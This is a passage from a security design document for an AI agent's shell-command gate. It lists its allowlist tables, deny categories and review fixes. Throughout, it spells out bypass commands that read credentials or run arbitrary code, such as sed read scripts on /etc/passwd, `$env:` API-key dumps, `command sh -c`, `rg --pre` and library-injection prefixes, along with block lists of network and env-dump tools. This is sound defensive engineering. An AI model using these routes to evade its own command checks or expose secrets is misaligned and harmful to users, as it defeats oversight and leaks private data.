  the content-read blacklist. **2026-08-20 review C2 tightening**: a pipeline
  consumer with an **explicit file-path argument** (`ls | head -100
  ~/.ssh/id_rsa`) is no longer a pure stdin transform and is demoted to
  trusted-read semantics — the path must be under `~/.kaya/` or it is denied
  with `[policy:trusted-read-miss]`; only the path-less form keeps the
  unconditional skip. **C2 false-positive regression fix (same-day re-review)**:
  `tr` accepts no file operands (both GNU and BSD report extra operand; SET is
  a character set, not a path) and is always allowed as stdin-only; the spaced
  forms of value-taking flags of `cut` / `sort` / `uniq` (`cut -d ':'` /
  `sort -t ':'` / `uniq -f 2`) no longer have their values misread as paths
  (both sides' VALUE_FLAGS tables amended in sync). **2026-08-20 review C1
  tightening**: `--name=value` inline (`sed --expression=p file`) and glued
  short options (`-eSCRIPT` / `-n5`) are recognized as value-taking flags and
  no longer skipped as ordinary flags — otherwise the file operand right after
  them would be misread as the script/pattern, the path set would be drained
  empty, and the "stdin-only allow" branch would make any file's content
  readable. Both sides (Rust `policy.rs` ↔ TS `runShellPolicy.ts`) fixed in
  sync + regression tests.
- **Trusted Read sub-stage** (2026-06-17, see `2026-06-17-trusted-read-root-design.md`):
  If the path args normalize to under `~/.kaya/`, allow `cat` / `head` / `tail` /
  `grep` / `bat` / `sed -n` (`view` was removed from this list on
  2026-10-04: it is `vim -R`, an interactive editor — the safety layer's REPL
  deny blocks the whole family, and with no TTY under run_shell it would hang
  and burn the tool budget; `less` / `more` are likewise not in the allow list —
  they stay in policy's FILE_READERS table only for path-shape parsing, and the
  safety REPL gate denies them at execution, consistent with the gate order
  documented here; the `awk` / `gawk` / `mawk` / `nawk` family is likewise
  REPL-denied in whole (defense against in-program `>` file writes) and stays in
  STREAM_TRANSFORMERS only for path-shape parsing — removed from this list in
  the 2026-10-06 review); writes are split by type:
  `sed -i` / `tee` / `mv` / `rm` are **still blocked entirely**; since
  round-68 (2026-08-05), `>` / `>>` redirects are allowed when the target
  normalizes to under `~/.kaya/` and has a safe extension (non-empty, not in
  BLOCKED_DOWNLOAD_EXTS), with `/dev/null` as an exception; `<>` is gated as
  a write, and `<` input redirects are gated by the trusted-read rules;
  since 2026-10-04, write targets under a `~/.kaya/` control-plane relative
  path are always denied — same list as trusted download, see above).
- **Default deny (allowlist-miss)**: A base command not in any of the 3 allowlist tables = reject. The LLM receives a structured error so it can retry in a different way.

- **v2.1.10 review security tightenings (H1 / H2 / M-sec-2 / M-sec-3, mirrored in Rust + TS)**:
  - **sed script commands (H1)**: in the same shape as the existing sed `w`
    (write) defense, sed script-body `r` / `R` (reads an arbitrary file into
    the output stream, e.g. `sed -n '1r /etc/passwd' ~/.kaya/x.txt`) and GNU
    sed `e` (executes a shell command) are now unconditionally denied
    (`[policy:blacklist]`, no trusted_root exception); the pipeline-position
    bypass via the pipeline-consumer skip (`ps aux | sed -n '1r ...'`) is
    closed too (Layer 1 no longer skips sed with w/r/R/e). Plain
    `sed -n '1,5p'` reads are unaffected.
  - **Windows env references (H2)**: the Windows-flavor METADATA short-circuit
    (`ls` / `Get-ChildItem` / `Write-Output` etc. passed on base match without
    inspecting arguments) used to let `ls env:` / `Get-ChildItem env:` /
    `Write-Output $env:OPENAI_API_KEY` dump environment variables (incl. API
    keys) — the env blacklist runs at Layer 7 and never saw them. Layer 2 now
    scans arguments on the Windows flavor: any token referencing the `env:`
    PSDrive or a `$env:` expansion is denied (`[policy:blacklist]`; Unix
    behavior is byte-identical; the `$env:USERPROFILE` form for trusted
    paths is a deliberately accepted false positive — use `%USERPROFILE%`).
  - **Path-less recursive search (M-sec-2)**: `grep -r <pat>` / `-R` /
    `--recursive` with no file operand recursively reads the **current working
    directory** per GNU semantics, and bare `rg` / `ag` / `ack` recurse by
    default — the empty-path branch used to allow them as stdin-only. The
    implicit `.` now goes through the trusted-root check: denied with
    `[policy:trusted-read-miss]` when cwd is outside `~/.kaya/`; pipeline
    position (`ls | grep -r x`) is handled the same way (grep -r ignores
    stdin and reads cwd), while `ls | rg x` (reads the pipe) is unaffected.
  - **Content/size oracles in METADATA (M-sec-3)**: `wc` / `md5` / `shasum` /
    `sha256sum` with file path arguments now go through the trusted-root
    check — `wc -c ~/.ssh/id_rsa` (size oracle) / `md5 <file>` (content-hash
    oracle) outside the root are denied (`[policy:trusted-read-miss]`);
    path-less stdin / pipeline uses (`du | wc -l`, `md5 -s hello`) and true
    metadata commands (`ls` / `stat`) are unaffected.

- **v2.1.10 review R2 security tightenings (C-R2-1 / H-R2-1 / H-R2-2 /
  M-R2-1 / M-R2-2 / L-R2-3, mirrored in Rust + TS)**:
  - **`command` prefix exec channel (C-R2-1, Critical)**: `command` sits in
    METADATA for the `command -v <name>` pure query, but `command <cmd>
    [args…]` is a generic exec prefix — with Layer 2 short-circuiting without
    inspecting args, `command cat /etc/passwd` / `command sh -c 'id'` /
    `command env` / `command xargs ls` all passed (equivalent to arbitrary
    command execution, also bypassing command-name blacklists like
    `\bxargs\b`). Layer 2 now special-cases base == `command`: only
    `command -v/-V <name>` pure queries are allowed; every other form is
    denied with `[policy:blacklist]` (fail-closed — no re-classification
    after stripping the prefix).
  - **sed w/r/R/e glued / no-space / relative-path gaps (H-R2-1)**: the H1
    w/r/R/e regexes are tightened again — a unified `(?:\b|[0-9$])` prefix
    position (covers the `1w /etc/x` address-glued form), the path anchor
    is **removed** from w/r/R (`1w ../.zshrc` — run_shell defaults to
    cwd=~/.kaya, so `..` reaches $HOME and chains with trusted download
    into a no-confirmation ~/.zshrc write; `w/etc/x` no-space glued form
    — all denied regardless of the target's shape), and `e` is widened to
    `\s*\S`. The safety layer gains a matching DANGEROUS backstop
    (`DANGEROUS_SED_SCRIPT_WRITE_READ_RE`, same shape as the awk
    precedent). Deliberate fail-closed false positives (pinned by tests on
    both sides): substitution texts starting with `w`/`e` right after `/`
    (`sed 's/a/e x/'`, `sed 's/wow/x/'`, `sed 's/error/ERROR/g'`); normal
    `s/foo/bar/` and `sed -n '1,5p'` are unaffected.
  - **trusted download URL host validation (H-R2-2)**: ① host numeric-form
    normalization gap — curl parses hosts with inet_aton semantics, so
    `http://127.1:8080/` (short dotted), `http://2130706433/` (decimal),
    `http://0x7f000001/` (hex) all resolve to 127.0.0.1, but only the
    standard dotted-quad form was recognized → non-standard numeric forms
    are now denied outright (fail-closed); ② private ranges are all denied:
    RFC1918 (10/8, 172.16/12, 192.168/16) + 169.254/16 + CGNAT
    (100.64/10) + unspecified + broadcast + documentation ranges + v6
    fc00::/7 (ULA) / fe80::/10 (link-local) / v4-mapped
    (`::ffff:127.0.0.1`) — harvesting internal services is SSRF too; the
    trade-off is that trusted downloads can no longer reach intranet
    addresses at all; ③ `--resolve` / `--connect-to` are removed from the
    trusted-download flag allowlist (they decouple the vetted URL host
    from the actual connection target; non-trusted curl is unaffected —
    it already falls to the network-read blacklist wholesale).
  - **Subcommand exec surface of METADATA bases (M-R2-1 + R3/R5)**: `rustup run` /
    `npm exec` / `npm dlx` / `npm run` / `npm run-script` / `npm explore` /
    `npm init|create` (equivalent to `npx create-*` — downloads the package
    and immediately runs its bin; same for pnpm) /
    `cargo run|build|test|bench|install|script` / `pip download` /
    `brew ruby` / `brew irb` are all denied (`[policy:blacklist]` —
    toolchain exec channel / package download-and-execute /
    package.json scripts / build.rs RCE / sdist build execution /
    Homebrew's embedded Ruby, respectively); since R5, any non-query yarn
    form is denied (whitelist inversion — yarn classic's bare-script
    shorthand `yarn build` is the same exec surface, and bare `yarn` means
    install), and `bun` is removed from the allowlist entirely (a JS runtime:
    `bun -e` / `bun --print` / `bun <file>` are arbitrary execution).
    The check is "any token after
    the base exactly matches the deny list" (fail-closed: a leading global
    value flag like `cargo --config x=1 build` must not fool it); pure
    query forms (`rustup show` / `npm ls` / `npm view` / `cargo --version`
    / `pip show` / `brew info`) are unaffected. Deliberate false positive:
    `brew info ruby` (a formula that happens to share the name). Windows
    note: npm is `npm.cmd`; `table_base_key` strips `.exe` but not `.cmd`,
    so `npm.cmd exec` falls to allowlist-miss (already fail-closed).
  - **xcrun / launchctl whitelist inversion (2026-10-04 review, H1)**: both
    sit in the macOS METADATA table whose short-circuit skips argument
    checks, but `xcrun <tool> [args]` executes arbitrary tools
    (`xcrun python3 -c …` / `xcrun swift` / `xcrun simctl spawn` — the
    safety recursion only checks the DANGEROUS table, which
    `open().read()` does not trip), and `launchctl submit|kickstart|setenv`
    are code-exec / global-state channels (safety's OP_LAUNCHCTL only
    covers load/unload/start/stop/bootstrap/bootout). Only pure query
    forms are now allowed: `xcrun [--sdk <name>] [--toolchain <id>]
    (--find <tool> | --show-sdk-*)` (a query flag must be present; any
    other token is denied) and `launchctl
    list|print|print-cache|print-disabled` (bare launchctl = interactive
    REPL, also denied) (`[policy:blacklist]`).
  - **Exec-flag deny table (2026-10-04 review, H2)**: flags whose value is
    a command to **execute**, same risk class as `find -exec` —
    `rg --pre <cmd>` / `--pre-glob` / `--hostname-bin` (rg forks
    `<cmd> <file>` for every input file; `rg --pre=sh foo ~/.kaya/dl.txt`
    plus a trusted download is a complete RCE chain — the flag value is
    stripped during path extraction and invisible to it), and GNU
    `sort --compress-program <cmd>`. Both spaced and inline `=` forms are
    denied, at first position and in pipelines (`[policy:blacklist]`);
    non-exec inline `=` flags (`rg --glob=*.rs` / `--max-count=5`, etc.)
    are unaffected.
  - **grep recursive-detection variants (M-R2-2)**: the grep-family
    value-flag table gains `-d` / `--directories` (a `recurse` value is
    `-r` in disguise — recognized in spaced, inline, and glued forms;
    non-`recurse` values like `-d skip` are not misjudged); long-flag
    recursive detection now follows GNU getopt_long prefix-abbreviation
    semantics (valid prefixes of `--recursive` and
    `--dereference-recursive`; the ambiguous `--r` is treated as recursive,
    fail-closed).
  - **wc `--files0-from` (L-R2-3)**: its value (FILE — a file list whose
    entries wc then reads one by one) is now collected into the path
    extraction and goes through the trusted-root check (both inline and
    spaced forms); previously it was absent from the value-flag table, so
    the inline form was skipped wholesale and the empty path set passed
    as stdin-only.

- **v3.0.7 security-review hardening batch (2026-10-08, unified fixes after a
  four-track code audit; both mirrors synchronized)**:
  - **Multi-line command segmentation (V1)**: `split_segments_for` now lists
    `\n` / `\r` as segment delimiters (no splitting inside quotes; `\r\n` is a
    single boundary), and every segment passes the complete gate independently
    — previously only `|` / `&` / `;` segmented, so `ls /bin\ncurl …` let the
    first line through via METADATA while the second line ran any command
    completely unchecked (verified exploitable on both zsh and PowerShell).
    Trade-off: the body lines of a multi-line heredoc become independent
    segments and are denied (fail-closed — the lexical layer cannot
    distinguish a heredoc body from a second command line; the single-line
    `<<EOF` form is unchanged).
  - **zsh-specific execution surfaces (V2)**: the command-substitution scan
    now also detects unquoted `=(` (zsh process substitution) and the
    glob-qualifier execution forms (`*(e:…:)` / `*(+cmd)`) — previously
    `ls =(cmd)` reached execution via the METADATA short-circuit. Unix (zsh)
    branch only; bash has no such syntax, and the Windows branch already
    denies every bare `(`.
  - **Brace-expansion escape (V3)**: an unquoted `{` / `}` appearing in a
    segment is denied with `[policy:blacklist]` — from the lexical
    normalization perspective `cat {~/.kaya/a,/etc/shells}` looks like
    relative paths, but at execution time zsh/bash expand absolute paths out
    of it and escape the trusted root. Unix flavors only (PowerShell's `{…}`
    is a scriptblock literal with no brace-expansion semantics — a blanket
    denial would kill `Where-Object { … }`); quoted braces (`awk '{print}'`)
    are unaffected.
  - **Env-prefix assignment name lookup (V4)**: when the **variable name** of
    a `VAR=value cmd` segment's leading prefix hits the dangerous table
    (`DYLD_*` / `LD_PRELOAD` / `LD_LIBRARY_PATH` / `LD_AUDIT` / `BASH_ENV` /
    `ENV` / `ZDOTDIR` / `PYTHONPATH` / `PYTHONSTARTUP` / `PYTHONINSPECT` /
    `NODE_OPTIONS` / `NODE_PATH` / `PERL5OPT` / `PERL5LIB` / `RUBYOPT` /
    `RUBYLIB` / `GIT_SSH_COMMAND` / `GIT_SSH` / `GIT_EDITOR` / `GIT_PAGER` /
    `EDITOR` / `VISUAL`, case-insensitive), it is denied — closing the
    `DYLD_INSERT_LIBRARIES=… <whitelisted command>` dynamic-library injection
    chain; the same batch extends `BLOCKED_DOWNLOAD_EXTS` with `.dylib .so
    .dll .ps1 .psm1 .psd1 .jar .scr .hta .vbs .pyw .wasm` (the redirect and
    trusted-download entries use the same caliber).
  - **Select-String unknown flags fail closed (V5, Windows)**: prefix
    abbreviations of `-LiteralPath` such as `-lit` were previously skipped as
    unknown flags, and the emptied path set then passed as stdin-only
    (arbitrary file read); now any unknown `-` flag on select-string is
    denied as trusted-read-miss (false-positiving legal valueless flags like
    `-CaseSensitive` is a deliberate trade-off — spell the flag out in full).
  - **Windows trailing space/dot (V6)**: a redirect / trusted-download target
    with a trailing space or `.` is denied outright — Windows CreateFile
    strips trailing characters, so `evil.exe ` actually writes `evil.exe`,
    bypassing the extension blacklist.
  - **Credential-directory hard denial moved up to the policy layer (V7)**:
    the list is promoted to the single source of truth
    `policy.rs::CREDENTIAL_DIR_RELS` (list_dir now references the same list)
    and extended (`.terraform.d` / `.ollama` / `.huggingface` /
    `.local/share/keyrings` / `.config/openai` / `.codex` / `.claude`);
    METADATA-table commands (`ls` / `stat` / `du` etc.) are denied with
    `[policy:trusted-read-miss]` when a path argument — or, for path-less
    forms, the cwd — hits a credential directory: previously `ls -la ~/.ssh`
    short-circuited through METADATA, bypassing the list_dir layer's
    "enumeration is information leakage" protection; `mdfind` is removed from
    the allowlist on all platforms (Spotlight searches by content across the
    whole disk, and the path gate cannot constrain its query semantics).
    **2026-10-09 review hardening**: ① `~user` forms fail closed —
    `expand_tilde` only expands `~` / `~/`, so `ls ~jack/.ssh` remained a
    literal after normalization and never matched (passing straight through,
    while zsh expands it at exec time); now `~<current-username>` (taken
    from the home basename) is normalized to home before the check, every
    other `~user` form is denied as a hit (conservatively over-denying
    `~other/Documents` — the safe direction), and an empty home basename
    (no username available) also fails closed; ② case folding — on macOS
    (APFS is case-insensitive by default) and Windows both sides are
    lowercased for the comparison (previously only the home side was
    lowercased on Windows, so the mixed-case `Library/Keychains` entry
    could never match, and on macOS the lowercase `~/library/keychains`
    form slipped through); Linux stays case-sensitive. **Known boundaries
    (deliberately out of scope)**: glob forms (`ls -d ~/.s*`) and recursive
    enumeration rooted at home itself (`find ~` / `tree ~` / `du ~`) are
    NOT covered by V7's literal matching — the lexical layer cannot expand
    wildcards, and listing the parent with `ls -la ~` is intentionally kept
    allowed; these forms only leak filenames — **content reads remain
    gated by trusted-read** (credential directories are outside the trusted
    root, so `cat` and the other FILE_READERS are always denied).
  - **Restricted paths**. With `restrict_sensitive_reads` enabled,
    trusted-read hits on the
    `codex/` / `codex-runtime/` / `memory/` / `audit/` / `conversations/` / `channels/` / `remote/` /
    `debug/` / `tmp-images/` / `terminal/` subtrees (including recursive reads of the root
    itself) are always denied. On macOS and Windows, Kaya normalizes case before matching. Linux keeps case-sensitive matching.
    Codex workspace commands and their subprocesses cannot directly read or modify raw
    scrollback in `~/.kaya/terminal/`, even when the parent project is authorized.
    Dedicated terminal tools retain their session and AGY checks. Reads of `history/`
    (shell command history) and `logs/` (app_log) still pass through output scrubbing
    and may expose private content that does not look like a secret.
    The TS audit mirror accepts `restrictSensitiveReads` (default false) and mirrors all sensitive-directory, model-library backup, exact usage-event, input-redirect, pipeline, recursive-cwd and content-hash checks. Restricted contexts preserve Rust decision / stage semantics; ordinary desktop contexts retain their existing read access.
    **Added 2026-10-26 (the cloud usage upload's local state)**: a
    trusted-read hit on `usage/upload-<deployment>.json` or its atomic-write temp file
    `usage/upload-<deployment>.json.tmp` (holding the account id, device id and
    provider dimension mapping) is denied (also **only for IM channel
    turns**) — and the **`usage/` subtree is
    judged per path, admitting only the usage event files**: the
    directory itself (an explicit-path recursive read
    `grep -r x ~/.kaya/usage`, or a bare recursive search with cwd set to
    that directory), the state files, the atomic-write temp file, the
    cross-process lock file, and every wildcard form that would match
    them (`~/.kaya/usage/*`, `upload.json*`, `upload-*.json*` — the lexical layer cannot
    expand wildcards, so blocking exact paths alone does not hold) are
    denied. The **usage event files**
    (`usage/events-YYYY-MM-DD.jsonl`, counts plus provider / model
    identifiers only) stay readable, and the `usage/` subtree is **not**
    on the sensitive-directory list; the case-folding semantics are the
    same ones (macOS / Windows lowercase, Linux case-sensitive).

**Why trusted read cannot leak**: The scrubber still runs. If the read content
contains AWS keys / API keys / PEM blocks, they continue to be redacted. The
audit trail's `ToolCallCompleted` event tags it with `stage: "trusted_read"`, and
the judge rule skips the "reader-without-redaction" check.

**Escape interception**: `..` escapes (pre-/post-normalization comparison),
prefix-similarity tricks (`kaya-other/` looks like a subdirectory of `kaya/` but
isn't) are caught server-side by tokenization + normalization + prefix checking.

### 5.1.1 Policy's 3 tables + 7 deny categories (Round-67, 2026-07-05)

The original binary allow/deny-list structure was rebuilt into **3 semantic tables + a permanent blacklist + an allowlist-miss catch-all**. The deny reason the LLM receives now carries a structured `[stage:subcategory]` prefix that maps precisely to one of the 7 categories below. The system prompt (`policy_prompt::render_allowed_section_*`) and the run_shell tool description (`tools/run_shell.rs::rules_prose`) are generated from the same data source — **single source of truth, no drift**.

| Table | Commands | Allowed when | Denied when |
|---|---|---|---|
| **METADATA** | `ls` / `ps` / `netstat` / `df` / `wc` / `find` / `uname` / `whoami` / `date` etc. | always | never (exceptions since the v2.1.10 review: `wc` / `md5` / `shasum` / `sha256sum` with an out-of-root file path arg are denied as trusted-read-miss — content/size oracles; on the Windows flavor, args referencing `env:` / `$env:` are denied — env dump; since R2: `command` only allows the `-v/-V <name>` pure query, and the `rustup run` / `npm exec|dlx|run|run-script|explore|init|create` (same for pnpm) / non-query `yarn` (whitelist inversion — yarn classic's bare-script shorthand `yarn build` included, bare `yarn` means install) / `cargo run|build|test|bench|install|script` / `pip download` / `brew ruby|irb` subcommand exec surface is denied with [policy:blacklist]; `bun` is removed from the allowlist entirely (R5 — a JS runtime: `bun -e` / `bun --print` / `bun <file>` are arbitrary execution, aligned with node/python/deno → allowlist-miss); since 2026-10-04: `xcrun` only allows the `--find` / `--show-sdk-*` pure queries and `launchctl` only allows `list|print|print-cache|print-disabled` (whitelist inversion, all other forms denied with [policy:blacklist]); `systemctl` only allows pure-query verbs such as `status|show|cat|is-*|list-*|get-default|show-environment` (same whitelist inversion — `edit` / `set-environment` / `link` / `preset` / `daemon-reload` / bare invocations are all denied; known boundary: `-H/--host` ssh-es to the given host and `show-environment` reads PID1's environment — recorded here)) |
| **STREAM_TRANSFORMERS** | `head` / `tail` / `sort` / `grep` / `awk` / `sed` / `cut` / `tr` / `uniq` etc. | non-first position with no explicit path arg always (since 2026-08-20: a pipeline-position entry with an explicit path arg is gated by trusted-read; `tr` excepted — it accepts no file operands and is always stdin-only); first position with no file arg; first position + file under `~/.kaya/` | first position + file outside `~/.kaya/`; pipeline position + explicit path outside `~/.kaya/`; `sed -i` (a write) always; sed script-body `w` / `r` / `R` / `e` commands always (v2.1.10 review H1); path-less recursive searches (`grep -r`, bare `rg`) when cwd is outside the root (v2.1.10 review M-sec-2) |
| **FILE_READERS** | `cat` / `bat` / `view` / `less` / `more` / `xxd` / `hexdump` / `od` / `strings` / `base64` / `base32` (`source` removed in v2.1.10 review C1 — it executes rather than reads; always allowlist-miss) | file arg under `~/.kaya/` | file outside `~/.kaya/` |
| **Permanent blacklist** | shell escape / `eval` / `exec` / `xargs` / `curl` / `wget` / `nc` / `env` / `printenv` / `set` / `export` / `pbcopy` / `screencapture` / `open` / `history` etc. (`rm`/`sudo` belong to safety DANGEROUS, `osascript` to safety OPERATION, `tee` falls into allowlist-miss — none are in this table) | never | always |

**The 7 deny subcategories** (the `[stage:subcategory]` prefix):

- `[safety:dangerous]` destructive operations (`rm -rf` / `sudo` / `dd if=` / `mkfs` / `kill -9`)
- `[safety:repl]` REPL/interactive (`vim` / `view` / `less` / bare `python` / bare `node` / `irb` / `gh repl`)
- `[safety:operation]` system mutation (`npm install` / `brew install` / `systemctl` / `launchctl`)
- `[policy:blacklist]` permanent blacklist (shell escape / eval / exec / xargs / curl / wget / env dump / pbcopy / screencapture / open / history)
- `[policy:allowlist-miss]` base command not in any of the 3 allowlist tables
- `[policy:trusted-read-miss]` file reader / stream transformer with a path outside `~/.kaya/`
- `[policy:trusted-download-miss]` `curl -o` target outside `~/.kaya/` or unsafe extension (`.sh` / `.py` / `.exe` / `.dmg` / binary / installer)

**Privacy-surface analysis**: this change **does not widen the leak surface**. Legitimate stream-filter behavior like `ps aux | grep nginx`, which under the old model relied on the implicit "PIPELINE_CONSUMERS skip the blacklist" rule, is under the new model promoted from the blacklist to the non-first position of STREAM_TRANSFORMERS — **explicitly** legal. Likewise, sed `-n` (read-only) is allowed by the table, while sed `-i` (a write) is explicitly denied.

**Rust ↔ TS sync**: `src/lib/runShellPolicy.ts` and `src/lib/safety.ts` are mirrors the audit judge uses for deterministic replay — any addition/removal of table entries on the Rust side must be synchronized to the TS side **in the same PR**, otherwise audit-judge Pass 1 will report `decision-mismatch` / `stage-mismatch` for every recorded session. See [`docs/superpowers/specs/2026-07-05-policy-llm-alignment-design.md`](./superpowers/specs/2026-07-05-policy-llm-alignment-design.md).

**Bilingual deny text (localization Phase R4, 2026-10-06)**: the descriptions of the 7 deny categories and the human-readable labels of the three safety tables (DANGEROUS / REPL / OPERATION) exist in zh/en pairs — `DENY_CATEGORIES` / `DENY_CATEGORIES_EN` (policy.rs; the zh table is byte-frozen), safety.rs's `SafetyLabel = (zh, en)` label pairs, and `SafetyOptions.locale` (default zh). The deny reason is rendered in the turn's UI language (threaded via run_shell `execute`'s `locale`); the structured `[stage:subcategory]` prefix and all gate decision logic are identical across languages — only the human-readable part switches. zh output is byte-identical to pre-R4 (audit anchors / golden tests unaffected). The run_shell tool description's framing prose (`framing_prose`) is bilingual too. On the audit-judge replay side (the TS mirrors), the default locale follows the current UI locale (same source as Rust's `ChatOptions.locale`), so replay matches the recording on the same machine and language; known boundary: if the UI language is switched between recording and replay, the human part of safety reasons crosses languages and `normalizeReason` (which only strips the prefix) reports `reason-mismatch` — decision / stage comparisons are unaffected. A second known boundary (pre-existing, noted in the 2026-10-06 review): the Rust and TS tables do not list entries in exactly the same order, so when one command hits multiple rules the two sides join reasons in different orders and `normalizeReason` (which strips only the first prefix before comparing whole strings) may report `reason-mismatch` — again without affecting decision / stage comparisons. TS mirrors are structurally identical: `DENY_CATEGORIES_EN` (runShellPolicy.ts) and `{ zh, en }` label pairs in safety.ts, with prefix parity locked by tests on both sides.

### 5.2 Safety (dangerous-command detection)

Source: `crates/kaya-core/src/llm/safety.rs` (test count tracked in §11.1, three
sets of regex)

- **DANGEROUS**: `rm -rf` / disk / direct device writes / `dd if=` / `mkfs` / etc.;
  since 2026-10-04 this includes the `where-object` scriptblock backstop —
  Windows `where-object` sits in STREAM_TRANSFORMERS (pipeline-position args
  go unchecked), but its `{...}` block is an arbitrary-PowerShell exec
  surface. Plain filter usage stays allowed; only dangerous literals inside
  the block are denied — file reads (`ReadAllText` / `Get-Content` /
  `[IO.File]`), code execution (`Invoke-*` / `iex` / `Start-Process`), and
  network exfiltration (`curl` / `DownloadString`, etc.)
  (`[safety:dangerous]`, covering the `where-object` / `where` / `?` alias
  forms; the scan window runs from `{` to the next `|` or end of string,
  deliberately crossing `}` so nested scriptblocks cannot truncate it
  (2026-10-04 independent review I1), while legitimate cmdlets after the
  `|` are unaffected; known residual: an inner pipeline inside the block
  truncates the window — shallow literal scanning is meant to raise the
  cost of injection, not to be a complete parser)
- **REPL**: Bare invocations of `vim` / `view` / `less` / `python` / `node` / `irb` (which
  enter interactive mode)
- **OPERATION**: `sudo` / `brew install` / `kill` / `launchctl` /
  `diskutil eraseDisk` / etc.
- **Recursive depth 3**: Inner bodies of heredoc / `$(...)` / `` `...` `` /
  `eval` / `bash -c` are also scanned, to prevent "the LLM synthesizes a script
  and stuffs it into a heredoc for you to execute".
- **Default deny**: Not matching the whitelist = reject.

**Commands you type directly into the terminal do not pass through these two
gates** — you are responsible for your own shell behavior. This is a design
decision, not a vulnerability: typing `rm -rf` is not blocked, typing `kill` is
not blocked. We **do not** make that decision for you.

### 5.3 Windows Semantics Layer (Windows port Phase 1b, 2026-08-24)

On Windows the `run_shell` subprocess is PowerShell (Phase 1d), and Windows
PowerShell / pwsh ship with many Unix-style aliases (`cat` → Get-Content,
`ls` → Get-ChildItem, `rm` → Remove-Item, etc.), so **Unix command names still
execute on Windows**; conversely, dangerous Windows cmdlets do not exist on
Unix, and matching them there is harmless. Accordingly:

- **The three tables**: "Unix table as-is + Windows additions as a union".
  `OsFlavor` gains a `Windows` variant; `allowed_bases_for(flavor)` /
  `stream_transformers_for(flavor)` / `file_readers_for(flavor)` build per
  flavor (Macos → CORE ∪ MACOS_EXTRA; Windows → (CORE − `type` − `find`) ∪
  WINDOWS_EXTRA; Linux → CORE). **The `type` exception**: a pure metadata
  builtin on Unix, but a `Get-Content` alias (reads files) in pwsh — on
  Windows it is removed from METADATA and moved into FILE_READERS. **The
  `find` exception** (2026-08-24 review): a structural query on Unix, but
  find.exe on Windows has **grep semantics (reads file content)** — on
  Windows it is removed from METADATA and falls to allowlist-miss (the
  pwsh-correct `Select-String` is already in the stream-transformer table);
  `find` on macOS / Linux is unchanged. Windows additions: METADATA gains
  `where` / `tasklist` / `ipconfig` / `systeminfo` / `Get-Process` /
  `Get-ChildItem` / `Get-Location` and other read-only cmdlets;
  STREAM_TRANSFORMERS gains `Select-Object` / `Sort-Object` /
  `Select-String` / `Where-Object` / `Compare-Object` (**not**
  `ForEach-Object` — scriptblock code execution; **not** `Tee-Object` — the
  same T-junction disk write as tee); FILE_READERS gains `Get-Content` /
  `type` / `Format-Hex`. 2026-10-12 practicality revision: METADATA drops
  `Get-Volume` / `Get-Host` / `Write-Output` (no real use — they now fall to
  allowlist-miss) and gains `dir` / `gci` / `Get-FileHash` / `Get-Service` /
  `Get-PSDrive` / `Get-Member` (all read-only);
  STREAM_TRANSFORMERS gains `findstr` / `sls` / `select`; FILE_READERS gains
  `gc` (a Get-Content alias); and
  **TRUSTED_READ_BASES gains `Select-String` / `sls` / `findstr`** — previously
  they only worked in pipeline position, while first-position forms
  (`Select-String -Path f -Pattern p` / `findstr "p" f`) fell to
  allowlist-miss; the three commands do not exist on Unix, so the addition is
  inert there. findstr's file-reading `/g:` `/d:` flags get a dedicated
  path-extraction arm (unknown `/` flags fail closed — same philosophy as the
  Select-String V5 fix).
  **2026-10-12 release-review hardening (list-form escape)**: PowerShell
  comma arrays (`-Path a,b` / `gc a,b` read multiple files) and findstr's
  semicolon-separated `/d:` directory list are no longer gated as a single
  whole-token path — the value is split per element and every element goes
  through normalization + the trusted-root prefix check independently (any
  element outside the root denies; empty elements fail closed; the comma
  split applies only to Windows-only file-reader cmdlets — Unix bases are
  never split because commas are legal in Unix file names). findstr
  `/f:file` (read the file list from a file) is now denied outright — the
  bytes actually read are whatever paths the list names, so vetting only the
  list file itself is a transitive arbitrary-file read (precedent: sed
  `r`/`R` are denied the same way). TS mirror updated in the same batch.
  **Same-day round-2 follow-up on the same shape**: pwsh built-in aliases
  (`cat` → Get-Content, etc.) are treated with the target cmdlet's
  semantics — under the Windows flavor `cat a,b` is split per element too
  (`head`/`tail`/`bat`/`view` are NOT aliases and keep literal comma
  semantics); select-string's unknown `-` flags and bare-comma array
  continuations (`-Path ok , evil` / `-Path ok ,evil` / `-Path ok, evil`
  forms) now push `//`-prefixed always-deny markers
  (`//<unknown-flag:…>` / `//<comma-array:…>` — UNC / root-relative forms
  that deny regardless of cwd; run_shell's cwd defaults to the trusted
  root itself, so pushing the raw relative token could be joined onto cwd
  and pass the prefix check). Stated side effects: valueless switches like
  `-CaseSensitive` / `-SimpleMatch` and quoted comma-bearing file names
  yield to array semantics — fail-closed by design.
  **Same-day round-3 closure (expression paths & stop-parsing)**: ①
  Expression-path escape — a unified guard at the `extract_paths_for_base_for`
  exit: under the Windows flavor, any extracted path token still starting
  with `(` / `@` / `$` is replaced by a `//<expr-path:…>` always-deny
  marker (`(expr)` grouping and `@(...)` array subexpressions are
  additionally blocked by Layer 0a at the gate — this guard covers call
  paths that skip Layer 0a; runtime expansion of non-USERPROFILE
  `$env:VAR` is the layer this guard alone closes). Expandable home
  variables (`$HOME` / `${HOME}` / `$env:USERPROFILE`, with separator
  boundaries) are exempt; in-root file names beginning with `(` are
  denied as a deliberate fail-closed trade-off. ② The PowerShell
  stop-parsing token `--%` (after which %VAR% expands unconditionally in
  cmd.exe semantics and all static analyzability is lost) is denied at
  segment level — hooked before all layers, and denied even for in-root
  paths. ③ `Get-FileHash` inherits the same content-hash-oracle gate as
  md5/shasum (M-sec-3; `-Algorithm` values are not mistaken for paths,
  and the `-Path=` inline form is extracted). ④ `mount` is removed from
  the Windows METADATA table — the pwsh built-in alias `mount` →
  `New-PSDrive` (drive mapping incl. UNC/WebDAV, SMB outbound NTLM relay
  surface), same shape as the `type` / `find` exceptions; macOS / Linux
  `mount` unchanged. **Alias principle**: pwsh built-in aliases are
  always classified by the target cmdlet's real semantics (cat/type →
  Get-Content reads files, mount → New-PSDrive creates mappings), never
  by inheriting the Unix namesake's classification. TS mirror updated in
  the same batch.
  **Same-day round-4 closure (PSDrive qualifiers & colon-inline flags)**:
  ⑤ PSDrive qualifier path escape — multi-character qualifiers like
  `env:PATH` / `HKLM:\…` / `Variable:HOME` are not drive letters (the
  absolute-path check only recognizes single-letter drives), so they used
  to fall into the relative-path branch and get joined onto cwd (passing
  the prefix check when cwd == the trusted root), while at runtime pwsh
  reads them as PSDrive content (API keys in environment variables would
  reach the LLM context — empirically confirmed). `resolve_cleaned_for`
  now checks the first segment's qualifier before the cwd join
  (`[A-Za-z][A-Za-z0-9]*:` with a pre-colon length > 1 → fail-closed),
